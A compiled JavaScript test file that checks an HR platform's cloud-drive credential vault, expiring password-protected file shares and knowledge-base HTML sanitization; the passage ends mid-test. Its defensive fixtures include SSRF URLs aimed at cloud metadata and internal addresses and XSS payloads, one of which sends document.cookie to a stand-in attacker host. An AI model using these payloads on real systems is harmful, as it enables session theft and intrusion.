"use strict";
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
Object.defineProperty(exports, "__esModule", { value: true });
const crypto_1 = __importDefault(require("crypto"));
const http_1 = __importDefault(require("http"));
const express_1 = __importDefault(require("express"));
const vitest_1 = require("vitest");
const credential_vault_service_1 = require("../security/credential-vault.service");
const ssrf_guard_service_1 = require("../security/ssrf-guard.service");
const mockState = vitest_1.vi.hoisted(() => ({
    settings: new Map(),
}));
function settingCompositeKey(scope, scopeId, key) {
    return `${scope}::${scopeId ?? ""}::${key}`;
}
const mockPrisma = vitest_1.vi.hoisted(() => ({
    setting: {
        findFirst: vitest_1.vi.fn(async (args) => {
            const w = args?.where || {};
            const entry = mockState.settings.get(settingCompositeKey(w.scope || "TENANT", w.scopeId, w.key));
            if (!entry)
                return null;
            if (w.group && entry.group !== w.group)
                return null;
            return entry;
        }),
        findMany: vitest_1.vi.fn(async (args) => {
            const w = args?.where || {};
            const results = [];
            for (const entry of mockState.settings.values()) {
                if (w.scope && entry.scope !== w.scope)
                    continue;
                if (w.scopeId && entry.scopeId !== w.scopeId)
                    continue;
                if (w.group && entry.group !== w.group)
                    continue;
                if (typeof w.key === "string" && entry.key !== w.key)
                    continue;
                if (typeof w.key === "object" &&
                    w.key !== null &&
                    typeof w.key.startsWith === "string" &&
                    !String(entry.key || "").startsWith(w.key.startsWith)) {
                    continue;
                }
                results.push(entry);
            }
            return results;
        }),
        create: vitest_1.vi.fn(async (args) => {
            const data = args?.data || {};
            const k = settingCompositeKey(data.scope || "TENANT", data.scopeId, data.key);
            const now = new Date();
            const record = {
                id: `set_${mockState.settings.size + 1}_${crypto_1.default.randomBytes(4).toString("hex")}`,
                version: 1,
                ...data,
                createdAt: now,
                updatedAt: now,
            };
            mockState.settings.set(k, record);
            return record;
        }),
        update: vitest_1.vi.fn(async (args) => {
            const targetId = args?.where?.id;
            for (const [k, entry] of mockState.settings.entries()) {
                if (entry.id === targetId) {
                    const data = { ...(args?.data || {}) };
                    let nextVersion = entry.version || 1;
                    if (data.version && typeof data.version === "object" && data.version.increment) {
                        nextVersion += Number(data.version.increment);
                        delete data.version;
                    }
                    const updated = { ...entry, ...data, version: nextVersion, updatedAt: new Date() };
                    mockState.settings.set(k, updated);
                    return updated;
                }
            }
            throw new Error(`Setting '${targetId}' not found`);
        }),
        upsert: vitest_1.vi.fn(async (args) => {
            const uniq = args?.where?.scope_scopeId_key;
            const k = settingCompositeKey(uniq.scope, uniq.scopeId, uniq.key);
            const existing = mockState.settings.get(k);
            const now = new Date();
            const record = existing
                ? { ...existing, ...args.update, version: (existing.version || 1) + 1, updatedAt: now }
                : {
                    id: `set_${mockState.settings.size + 1}_${crypto_1.default.randomBytes(4).toString("hex")}`,
                    version: 1,
                    ...args.create,
                    createdAt: now,
                    updatedAt: now,
                };
            mockState.settings.set(k, record);
            return record;
        }),
    },
}));
vitest_1.vi.mock("../../prisma", () => ({
    prisma: mockPrisma,
    rawPrisma: mockPrisma,
}));
vitest_1.vi.mock("../../middleware/auth", () => ({
    requireAuth: (req, res, next) => {
        if (!req.user)
            return res.status(401).json({ error: "Unauthorized" });
        return next();
    },
}));
vitest_1.vi.mock("../../middleware/tenant-context.middleware", () => ({
    resolveTenantContext: (_req, _res, next) => next(),
}));
vitest_1.vi.mock("../../middleware/entitlements", () => ({
    requireCoreModule: () => (_req, _res, next) => next(),
}));
const cloud_drive_vault_service_1 = require("../cloud-drive-vault.service");
const tenant_storage_routes_1 = require("../../routes/tenant-storage.routes");
const knowledge_base_routes_1 = require("../../routes/knowledge-base.routes");
const deterministicDnsLookup = async (hostname) => {
    if (hostname === "rebind-imds.evil.test") {
        return [{ address: "169.254.169.254", family: 4 }];
    }
    if (hostname === "rebind-loopback.evil.test") {
        return [{ address: "127.0.0.1", family: 4 }];
    }
    if (hostname === "rebind-private.evil.test") {
        return [{ address: "10.20.30.40", family: 4 }];
    }
    return [{ address: "93.184.216.34", family: 4 }];
};
async function invokeApp(app, method, path, body, extraHeaders) {
    return new Promise((resolve, reject) => {
        const server = app.listen(0, "127.0.0.1", () => {
            const addr = server.address();
            if (!addr || typeof addr === "string") {
                server.close();
                reject(new Error("Failed to bind ephemeral port"));
                return;
            }
            const payload = body !== undefined ? JSON.stringify(body) : undefined;
            const headers = { ...(extraHeaders || {}) };
            if (payload !== undefined) {
                headers["content-type"] = "application/json";
                headers["content-length"] = Buffer.byteLength(payload);
            }
            const req = http_1.default.request({
                hostname: "127.0.0.1",
                port: addr.port,
                path,
                method,
                headers,
            }, (res) => {
                const chunks = [];
                res.on("data", (c) => chunks.push(c));
                res.on("end", () => {
                    const text = Buffer.concat(chunks).toString("utf8");
                    let json = null;
                    try {
                        json = text ? JSON.parse(text) : null;
                    }
                    catch {
                        json = null;
                    }
                    server.close(() => resolve({ status: res.statusCode || 0, json, text }));
                });
            });
            req.on("error", (err) => server.close(() => reject(err)));
            if (payload !== undefined)
                req.write(payload);
            req.end();
        });
    });
}
(0, vitest_1.describe)("CloudDriveVaultService, KbRevisionService & HTTP Routes", () => {
    (0, vitest_1.beforeEach)(() => {
        vitest_1.vi.clearAllMocks();
        mockState.settings.clear();
        cloud_drive_vault_service_1.CloudDriveVaultService.resetStore();
        cloud_drive_vault_service_1.CloudDriveVaultService.resetDnsLookup();
    });
    (0, vitest_1.afterEach)(() => {
        cloud_drive_vault_service_1.CloudDriveVaultService.resetStore();
        cloud_drive_vault_service_1.CloudDriveVaultService.resetDnsLookup();
    });
    // ─── 1. Cloud Drive OAuth Vault (Unit Tests) ───────────────────────────────
    (0, vitest_1.describe)("4-Provider Cloud Drive OAuth Vault", () => {
        (0, vitest_1.it)("exports all 4 exact cloud storage providers with OAuth endpoints, scopes, and required fields", () => {
            (0, vitest_1.expect)(cloud_drive_vault_service_1.CLOUD_STORAGE_PROVIDER_KEYS).toEqual(["google_drive", "onedrive", "dropbox", "box"]);
            (0, vitest_1.expect)(cloud_drive_vault_service_1.CLOUD_STORAGE_PROVIDERS.map((p) => p.providerKey)).toEqual([
                "google_drive",
                "onedrive",
                "dropbox",
                "box",
            ]);
            for (const provider of cloud_drive_vault_service_1.CLOUD_STORAGE_PROVIDERS) {
                (0, vitest_1.expect)(provider.authorizationUrl.startsWith("https://")).toBe(true);
                (0, vitest_1.expect)(provider.tokenEndpoint.startsWith("https://")).toBe(true);
                (0, vitest_1.expect)(provider.defaultScopes.length).toBeGreaterThan(0);
                (0, vitest_1.expect)(provider.requiredConfigFields).toEqual(["clientId", "clientSecret"]);
            }
        });
        (0, vitest_1.it)("encrypts OAuth secrets via Vault AES-256-GCM bound to tenant+provider AAD, masks reads, and isolates tenants", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            const rawClientSecret = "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Key9876";
            const rawAccessToken = "ya29.a0AfB_byC_secretGoogleDriveAccessToken1234";
            const rawRefreshToken = "1//0gRefreshTokenGoogleDriveVaultSecret5678";
            const saved = await cloud_drive_vault_service_1.CloudDriveVaultService.saveCloudDriveConfig("tenant-alpha", "google_drive", {
                clientId: "1234567890.apps.googleusercontent.com",
                clientSecret: rawClientSecret,
                accessToken: rawAccessToken,
                refreshToken: rawRefreshToken,
                accountEmail: "ops@alpha-corp.example",
                customEndpointUrl: "https://drive-proxy.alpha-corp.example/v3",
                rootFolderPath: "/HRMS-Vault",
                enabled: true,
            }, "user-admin-1", { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
            // Masked response must NEVER expose raw plaintext secrets
            (0, vitest_1.expect)(saved.providerKey).toBe("google_drive");
            (0, vitest_1.expect)(saved.configured).toBe(true);
            (0, vitest_1.expect)(saved.connected).toBe(true);
            (0, vitest_1.expect)(saved.accountEmail).toBe("ops@alpha-corp.example");
            (0, vitest_1.expect)(saved.hasClientSecret).toBe(true);
            (0, vitest_1.expect)(saved.hasAccessToken).toBe(true);
            (0, vitest_1.expect)(saved.hasRefreshToken).toBe(true);
            (0, vitest_1.expect)(saved.maskedClientSecret).toContain("9876");
            (0, vitest_1.expect)(saved.maskedClientSecret).not.toContain("superSecretGoogleDrive");
            (0, vitest_1.expect)(saved.maskedAccessToken).toContain("1234");
            (0, vitest_1.expect)(saved.maskedRefreshToken).toContain("5678");
            const savedJson = JSON.stringify(saved);
            (0, vitest_1.expect)(savedJson).not.toContain(rawClientSecret);
            (0, vitest_1.expect)(savedJson).not.toContain(rawAccessToken);
            (0, vitest_1.expect)(savedJson).not.toContain(rawRefreshToken);
            // Raw store snapshot must contain ZERO plaintext secrets — only v1 AES-256-GCM envelope
            const rawStoreDump = JSON.stringify(store.getRawSnapshot());
            (0, vitest_1.expect)(rawStoreDump).not.toContain(rawClientSecret);
            (0, vitest_1.expect)(rawStoreDump).not.toContain(rawAccessToken);
            (0, vitest_1.expect)(rawStoreDump).not.toContain(rawRefreshToken);
            const stored = await cloud_drive_vault_service_1.CloudDriveVaultService.getStoredCloudDriveRecord("tenant-alpha", "google_drive");
            (0, vitest_1.expect)(stored?.encryptedSecrets).toBeTruthy();
            (0, vitest_1.expect)(credential_vault_service_1.CredentialVaultService.isEncryptedEnvelope(stored?.encryptedSecrets)).toBe(true);
            // Verify decryption succeeds strictly with `${tenantId}:cloud_drive:${providerKey}` AAD
            const decrypted = credential_vault_service_1.CredentialVaultService.decryptJson("tenant-alpha", "cloud_drive:google_drive", stored.encryptedSecrets);
            (0, vitest_1.expect)(decrypted.clientSecret).toBe(rawClientSecret);
            (0, vitest_1.expect)(decrypted.accessToken).toBe(rawAccessToken);
            (0, vitest_1.expect)(decrypted.refreshToken).toBe(rawRefreshToken);
            // Cross-tenant and cross-provider AAD replay MUST fail closed
            (0, vitest_1.expect)(() => credential_vault_service_1.CredentialVaultService.decryptJson("tenant-beta", "cloud_drive:google_drive", stored.encryptedSecrets)).toThrowError(credential_vault_service_1.CredentialVaultError);
            (0, vitest_1.expect)(() => credential_vault_service_1.CredentialVaultService.decryptJson("tenant-alpha", "cloud_drive:onedrive", stored.encryptedSecrets)).toThrowError(credential_vault_service_1.CredentialVaultError);
            // listCloudDrives returns all 4 providers for tenant-alpha and zero leakage for tenant-beta
            const alphaList = await cloud_drive_vault_service_1.CloudDriveVaultService.listCloudDrives("tenant-alpha");
            (0, vitest_1.expect)(alphaList).toHaveLength(4);
            (0, vitest_1.expect)(alphaList.find((p) => p.providerKey === "google_drive")?.connected).toBe(true);
            (0, vitest_1.expect)(alphaList.find((p) => p.providerKey === "dropbox")?.configured).toBe(false);
            const betaList = await cloud_drive_vault_service_1.CloudDriveVaultService.listCloudDrives("tenant-beta");
            (0, vitest_1.expect)(betaList.every((p) => !p.configured && !p.connected && !p.hasClientSecret)).toBe(true);
        });
        (0, vitest_1.it)("generates RFC 7636 PKCE S256 authorization URLs and signed anti-CSRF state for all 4 providers", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            for (const providerKey of cloud_drive_vault_service_1.CLOUD_STORAGE_PROVIDER_KEYS) {
                await cloud_drive_vault_service_1.CloudDriveVaultService.saveCloudDriveConfig("tenant-pkce", providerKey, {
                    clientId: `client-${providerKey}-id`,
                    clientSecret: `secret-${providerKey}-value-9999`,
                    enabled: true,
                }, "admin-1", { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
                const started = await cloud_drive_vault_service_1.CloudDriveVaultService.generateOAuthPkceStart("tenant-pkce", providerKey, "https://app.masterhrms.example/oauth/callback", { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
                (0, vitest_1.expect)(started.providerKey).toBe(providerKey);
                (0, vitest_1.expect)(started.codeChallengeMethod).toBe("S256");
                (0, vitest_1.expect)(started.codeChallenge).toMatch(/^[A-Za-z0-9_-]{43}$/);
                (0, vitest_1.expect)(started.codeVerifier).toBeUndefined();
                const parsedUrl = new URL(started.authorizeUrl);
                (0, vitest_1.expect)(parsedUrl.searchParams.get("response_type")).toBe("code");
                (0, vitest_1.expect)(parsedUrl.searchParams.get("client_id")).toBe(`client-${providerKey}-id`);
                (0, vitest_1.expect)(parsedUrl.searchParams.get("redirect_uri")).toBe("https://app.masterhrms.example/oauth/callback");
                (0, vitest_1.expect)(parsedUrl.searchParams.get("code_challenge")).toBe(started.codeChallenge);
                (0, vitest_1.expect)(parsedUrl.searchParams.get("code_challenge_method")).toBe("S256");
                (0, vitest_1.expect)(parsedUrl.searchParams.get("state")).toBe(started.state);
                // Verify signed anti-CSRF state verification
                (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.verifyOAuthState("tenant-pkce", providerKey, started.state).valid).toBe(true);
                (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.verifyOAuthState("tenant-other", providerKey, started.state).valid).toBe(false);
                (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.verifyOAuthState("tenant-pkce", providerKey === "box" ? "dropbox" : "box", started.state).valid).toBe(false);
                (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.verifyOAuthState("tenant-pkce", providerKey, `${started.state}tampered`).valid).toBe(false);
            }
            // Verify stored PKCE verifier is encrypted in Vault and mathematically matches S256 challenge
            const sessions = await store.loadPkceSessions("tenant-pkce");
            (0, vitest_1.expect)(sessions).toHaveLength(4);
            for (const session of sessions) {
                (0, vitest_1.expect)(credential_vault_service_1.CredentialVaultService.isEncryptedEnvelope(session.encryptedCodeVerifier)).toBe(true);
                const decryptedVerifier = credential_vault_service_1.CredentialVaultService.decryptString("tenant-pkce", `cloud_drive_pkce:${session.providerKey}`, session.encryptedCodeVerifier);
                const recomputedChallenge = crypto_1.default
                    .createHash("sha256")
                    .update(decryptedVerifier, "ascii")
                    .digest("base64url");
                (0, vitest_1.expect)(recomputedChallenge).toBe(session.codeChallenge);
            }
        });
        (0, vitest_1.it)("blocks SSRF private/IMDS/loopback/DNS-rebinding URLs on custom endpoints, OAuth redirectUri, and indexed file links", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            const ssrfUrls = [
                "http://169.254.169.254/latest/meta-data/",
                "https://169.254.169.254/latest/meta-data/",
                "https://127.0.0.1:8080/internal",
                "https://localhost/admin",
                "https://10.0.0.15/drive",
                "https://192.168.1.50/files",
                "https://rebind-imds.evil.test/api",
                "https://rebind-loopback.evil.test/api",
                "https://rebind-private.evil.test/api",
            ];
            for (const badUrl of ssrfUrls) {
                await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.saveCloudDriveConfig("tenant-ssrf", "onedrive", { clientId: "cid-1", customEndpointUrl: badUrl, enabled: true }, "admin", { ssrfOptions: { dnsLookup: deterministicDnsLookup } })).rejects.toThrowError(ssrf_guard_service_1.SsrfGuardError);
                await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.indexCloudFileLink("tenant-ssrf", "box", { externalFileId: "ext-1", name: "evil.pdf", webUrl: badUrl }, { ssrfOptions: { dnsLookup: deterministicDnsLookup } })).rejects.toThrowError(ssrf_guard_service_1.SsrfGuardError);
            }
            // Also block SSRF on OAuth redirectUri
            await cloud_drive_vault_service_1.CloudDriveVaultService.saveCloudDriveConfig("tenant-ssrf", "dropbox", { clientId: "dbx-1", clientSecret: "dbx-secret-value-1234", enabled: true }, "admin", { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.generateOAuthPkceStart("tenant-ssrf", "dropbox", "https://127.0.0.1/callback", { ssrfOptions: { dnsLookup: deterministicDnsLookup } })).rejects.toThrowError(ssrf_guard_service_1.SsrfGuardError);
        });
        (0, vitest_1.it)("indexes cloud file links across providers with unified search and live syncedFileCount", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            await cloud_drive_vault_service_1.CloudDriveVaultService.indexCloudFileLink("tenant-files", "google_drive", {
                externalFileId: "gd-101",
                name: "Q4 Payroll Audit.pdf",
                mimeType: "application/pdf",
                sizeBytes: 245760,
                webUrl: "https://drive.google.com/file/d/gd-101/view",
                folderPath: "/Finance/2026",
            }, { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
            await cloud_drive_vault_service_1.CloudDriveVaultService.indexCloudFileLink("tenant-files", "box", {
                externalFileId: "box-202",
                name: "Employee Handbook.docx",
                mimeType: "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                sizeBytes: 88120,
                webUrl: "https://app.box.com/file/202",
                folderPath: "/HR/Policies",
            }, { ssrfOptions: { dnsLookup: deterministicDnsLookup } });
            const allFiles = await cloud_drive_vault_service_1.CloudDriveVaultService.listIndexedFiles("tenant-files");
            (0, vitest_1.expect)(allFiles).toHaveLength(2);
            const boxOnly = await cloud_drive_vault_service_1.CloudDriveVaultService.listIndexedFiles("tenant-files", "box");
            (0, vitest_1.expect)(boxOnly).toHaveLength(1);
            (0, vitest_1.expect)(boxOnly[0].externalFileId).toBe("box-202");
            const searchMatch = await cloud_drive_vault_service_1.CloudDriveVaultService.listIndexedFiles("tenant-files", undefined, {
                search: "payroll",
            });
            (0, vitest_1.expect)(searchMatch).toHaveLength(1);
            (0, vitest_1.expect)(searchMatch[0].providerKey).toBe("google_drive");
            const drives = await cloud_drive_vault_service_1.CloudDriveVaultService.listCloudDrives("tenant-files");
            (0, vitest_1.expect)(drives.find((d) => d.providerKey === "google_drive")?.syncedFileCount).toBe(1);
            (0, vitest_1.expect)(drives.find((d) => d.providerKey === "box")?.syncedFileCount).toBe(1);
            (0, vitest_1.expect)(drives.find((d) => d.providerKey === "onedrive")?.syncedFileCount).toBe(0);
        });
    });
    // ─── 2. Expiring Password-Protected Public File Shares (Unit Tests) ────────
    (0, vitest_1.describe)("Expiring Password-Protected Public File Shares", () => {
        (0, vitest_1.it)("stores tokens ONLY as SHA-256 hashes and passwords ONLY as salted scrypt hashes, enforcing 401/410 lifecycle", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            const secretPass = "UltraSecure!SharePass2026";
            const created = await cloud_drive_vault_service_1.CloudDriveVaultService.createSecureShare("tenant-share-a", {
                fileName: "Compensation-Bands-2026.pdf",
                fileId: "internal/tenant-share-a/secret-folder/file-77.pdf",
                storageProvider: "r2",
                mimeType: "application/pdf",
                sizeBytes: 512000,
                password: secretPass,
                maxDownloads: 2,
                expiresInHours: 12,
                createdBy: "hr-director-1",
            });
            (0, vitest_1.expect)(created.token.length).toBeGreaterThanOrEqual(40);
            (0, vitest_1.expect)(created.share.requiresPassword).toBe(true);
            (0, vitest_1.expect)(created.share.maxDownloads).toBe(2);
            (0, vitest_1.expect)(created.share.remainingDownloads).toBe(2);
            (0, vitest_1.expect)(created.share.status).toBe("active");
            // Raw store snapshot MUST NOT contain raw token or plaintext password
            const rawSnapshot = JSON.stringify(store.getRawSnapshot());
            (0, vitest_1.expect)(rawSnapshot).not.toContain(created.token);
            (0, vitest_1.expect)(rawSnapshot).not.toContain(secretPass);
            const expectedTokenHash = crypto_1.default.createHash("sha256").update(created.token).digest("hex");
            (0, vitest_1.expect)(rawSnapshot).toContain(expectedTokenHash);
            const storedShares = await store.loadShares("tenant-share-a");
            (0, vitest_1.expect)(storedShares[0].tokenHash).toBe(expectedTokenHash);
            (0, vitest_1.expect)(storedShares[0].passwordHash).toMatch(/^[0-9a-f]{32}:[0-9a-f]{64}$/);
            // Inspect returns strictly non-sensitive metadata (no internal paths, no tenantId, no hashes)
            const meta = await cloud_drive_vault_service_1.CloudDriveVaultService.inspectPublicShare(created.token);
            (0, vitest_1.expect)(meta).toEqual({
                fileName: "Compensation-Bands-2026.pdf",
                mimeType: "application/pdf",
                sizeBytes: 512000,
                requiresPassword: true,
                remainingDownloads: 2,
                expiresAt: created.share.expiresAt,
            });
            const metaDump = JSON.stringify(meta);
            (0, vitest_1.expect)(metaDump).not.toContain("tenant-share-a");
            (0, vitest_1.expect)(metaDump).not.toContain("secret-folder");
            (0, vitest_1.expect)(metaDump).not.toContain(expectedTokenHash);
            // Wrong password -> HTTP 401 INVALID_SHARE_PASSWORD (does NOT consume download count)
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(created.token, { password: "WrongPassword" })).rejects.toMatchObject({ statusCode: 401, code: "INVALID_SHARE_PASSWORD" });
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(created.token, {})).rejects.toMatchObject({ statusCode: 401, code: "INVALID_SHARE_PASSWORD" });
            // Valid download #1 -> 200, remainingDownloads: 1
            const dl1 = await cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(created.token, {
                password: secretPass,
                ipAddress: "203.0.113.10",
            });
            (0, vitest_1.expect)(dl1.authorized).toBe(true);
            (0, vitest_1.expect)(dl1.downloadNumber).toBe(1);
            (0, vitest_1.expect)(dl1.remainingDownloads).toBe(1);
            // Valid download #2 -> 200, remainingDownloads: 0
            const dl2 = await cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(created.token, {
                password: secretPass,
                ipAddress: "203.0.113.11",
            });
            (0, vitest_1.expect)(dl2.downloadNumber).toBe(2);
            (0, vitest_1.expect)(dl2.remainingDownloads).toBe(0);
            // Download #3 -> HTTP 410 SHARE_DOWNLOAD_LIMIT_REACHED
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(created.token, { password: secretPass })).rejects.toMatchObject({ statusCode: 410, code: "SHARE_DOWNLOAD_LIMIT_REACHED" });
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.inspectPublicShare(created.token)).rejects.toMatchObject({ statusCode: 410, code: "SHARE_DOWNLOAD_LIMIT_REACHED" });
            // Cross-tenant isolation: tenant-share-b cannot list or revoke tenant-share-a's share
            (0, vitest_1.expect)(await cloud_drive_vault_service_1.CloudDriveVaultService.listShares("tenant-share-b")).toEqual([]);
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.revokeShare("tenant-share-b", created.share.id, "attacker")).rejects.toMatchObject({ statusCode: 404, code: "SHARE_NOT_FOUND" });
            // listShares never exposes raw token, tokenHash, or passwordHash
            const listed = await cloud_drive_vault_service_1.CloudDriveVaultService.listShares("tenant-share-a");
            (0, vitest_1.expect)(listed).toHaveLength(1);
            (0, vitest_1.expect)(listed[0].status).toBe("exhausted");
            (0, vitest_1.expect)(JSON.stringify(listed)).not.toContain(created.token);
            (0, vitest_1.expect)(JSON.stringify(listed)).not.toContain(expectedTokenHash);
            (0, vitest_1.expect)(JSON.stringify(listed)).not.toContain(storedShares[0].passwordHash);
        });
        (0, vitest_1.it)("enforces expiration (HTTP 410 SHARE_EXPIRED) and instant revocation (HTTP 410 SHARE_REVOKED)", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.CloudDriveVaultService.setStore(store);
            const expShare = await cloud_drive_vault_service_1.CloudDriveVaultService.createSecureShare("tenant-life", {
                fileName: "Board-Deck.pdf",
                expiresInHours: 1,
            });
            // Still valid now
            const activeMeta = await cloud_drive_vault_service_1.CloudDriveVaultService.inspectPublicShare(expShare.token);
            (0, vitest_1.expect)(activeMeta.fileName).toBe("Board-Deck.pdf");
            // Expired 2 hours later -> HTTP 410 SHARE_EXPIRED
            const twoHoursLater = new Date(Date.now() + 2 * 3600 * 1000);
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.inspectPublicShare(expShare.token, { now: twoHoursLater })).rejects.toMatchObject({ statusCode: 410, code: "SHARE_EXPIRED" });
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(expShare.token, { now: twoHoursLater })).rejects.toMatchObject({ statusCode: 410, code: "SHARE_EXPIRED" });
            // Instant revocation -> HTTP 410 SHARE_REVOKED
            const revShare = await cloud_drive_vault_service_1.CloudDriveVaultService.createSecureShare("tenant-life", {
                fileName: "Revocable-Report.xlsx",
                expiresInHours: 48,
            });
            const revoked = await cloud_drive_vault_service_1.CloudDriveVaultService.revokeShare("tenant-life", revShare.share.id, "security-admin");
            (0, vitest_1.expect)(revoked.status).toBe("revoked");
            (0, vitest_1.expect)(revoked.revokedBy).toBe("security-admin");
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.inspectPublicShare(revShare.token)).rejects.toMatchObject({ statusCode: 410, code: "SHARE_REVOKED" });
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.CloudDriveVaultService.accessPublicShare(revShare.token)).rejects.toMatchObject({ statusCode: 410, code: "SHARE_REVOKED" });
        });
    });
    // ─── 3. Knowledge Base XSS Sanitization, Revisions, Rollback & Voting ──────
    (0, vitest_1.describe)("KbRevisionService (XSS Sanitization, Revisions, Rollback & Voting)", () => {
        (0, vitest_1.it)("strips XSS payloads while preserving safe HTML structure", () => {
            const malicious = [
                "<h2>VPN Setup Guide</h2>",
                '<p onclick="stealCookies()">Follow these steps:</p>',
                '<script>fetch("https://evil.test?c=" + document.cookie)</script>',
                '<ul><li>Install client</li><li>Run <code>vpn connect</code></li></ul>',
                '<img src="x" onerror="alert(1)" />',
                '<a href="javascript:alert(1)">Bad Link</a>',
                '<a href="https://docs.masterhrms.example/vpn" target="_blank">Official Docs</a>',
                '<svg onload="alert(1)"><circle r="10"/></svg>',
                '<iframe src="https://evil.example/embed"></iframe>',
            ].join("");
            const clean = cloud_drive_vault_service_1.KbRevisionService.sanitizeArticleContent(malicious);
            (0, vitest_1.expect)(clean).toContain("<h2>VPN Setup Guide</h2>");
            (0, vitest_1.expect)(clean).toContain("<p>Follow these steps:</p>");
            (0, vitest_1.expect)(clean).toContain("<ul><li>Install client</li><li>Run <code>vpn connect</code></li></ul>");
            (0, vitest_1.expect)(clean).toContain('<a href="https://docs.masterhrms.example/vpn" target="_blank" rel="noopener noreferrer">Official Docs</a>');
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("<script");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("onerror");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("onclick");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("onload");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("javascript:");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("<svg");
            (0, vitest_1.expect)(clean.toLowerCase()).not.toContain("<iframe");
        });
        (0, vitest_1.it)("records incremental revisions with SHA-256 hashes, supports append-only rollback, and tracks deduplicated helpfulness votes", async () => {
            const store = new cloud_drive_vault_service_1.InMemoryCloudDriveKbStore();
            cloud_drive_vault_service_1.KbRevisionService.setStore(store);
            const v1 = await cloud_drive_vault_service_1.KbRevisionService.recordRevision("tenant-kb", "art-1", {
                title: "Leave Policy",
                summary: "Annual leave rules",
                content: "<h2>Annual Leave</h2><p>20 days per year.</p>",
                editedBy: "alice",
            });
            const v2 = await cloud_drive_vault_service_1.KbRevisionService.recordRevision("tenant-kb", "art-1", {
                title: "Leave Policy (Updated)",
                summary: "Updated leave rules",
                content: "<h2>Annual Leave</h2><p>25 days per year.</p><script>alert(1)</script>",
                editedBy: "bob",
            });
            (0, vitest_1.expect)(v1.version).toBe(1);
            (0, vitest_1.expect)(v1.versionLabel).toBe("v1");
            (0, vitest_1.expect)(v1.contentHash).toMatch(/^[0-9a-f]{64}$/);
            (0, vitest_1.expect)(v2.version).toBe(2);
            (0, vitest_1.expect)(v2.versionLabel).toBe("v2");
            (0, vitest_1.expect)(v2.content).not.toContain("<script");
            (0, vitest_1.expect)(v2.contentHash).not.toBe(v1.contentHash);
            // Roll back to v1 -> records v3 restoring v1 content cleanly
            const rollback = await cloud_drive_vault_service_1.KbRevisionService.getRevisionForRollback("tenant-kb", "art-1", v1.id, { editedBy: "carol" });
            (0, vitest_1.expect)(rollback.revision.version).toBe(3);
            (0, vitest_1.expect)(rollback.revision.versionLabel).toBe("v3");
            (0, vitest_1.expect)(rollback.revision.restoredFromRevisionId).toBe(v1.id);
            (0, vitest_1.expect)(rollback.title).toBe("Leave Policy");
            (0, vitest_1.expect)(rollback.content).toBe("<h2>Annual Leave</h2><p>20 days per year.</p>");
            (0, vitest_1.expect)(rollback.revision.contentHash).toBe(v1.contentHash);
            const history = await cloud_drive_vault_service_1.KbRevisionService.listRevisions("tenant-kb", "art-1");
            (0, vitest_1.expect)(history.map((r) => r.versionLabel)).toEqual(["v3", "v2", "v1"]);
            // Cross-tenant isolation on revisions
            (0, vitest_1.expect)(await cloud_drive_vault_service_1.KbRevisionService.listRevisions("tenant-other", "art-1")).toEqual([]);
            await (0, vitest_1.expect)(cloud_drive_vault_service_1.KbRevisionService.getRevisionForRollback("tenant-other", "art-1", v1.id)).rejects.toMatchObject({ statusCode: 404, code: "REVISION_NOT_FOUND" });
            // Helpfulness voting with per-voter deduplication and vote switching
            const vote1 = await cloud_drive_vault_service_1.KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
                voterKey: "emp-1",
                helpful: true,
            });
            (0, vitest_1.expect)(vote1).toMatchObject({ helpfulCount: 1, unhelpfulCount: 0, totalVotes: 1, helpfulRatio: 1 });
            const vote2 = await cloud_drive_vault_service_1.KbRevisionService.recordArticleVote("tenant-kb", "art-1", {
                voterKey: "emp-2",
                helpful: false,
            });
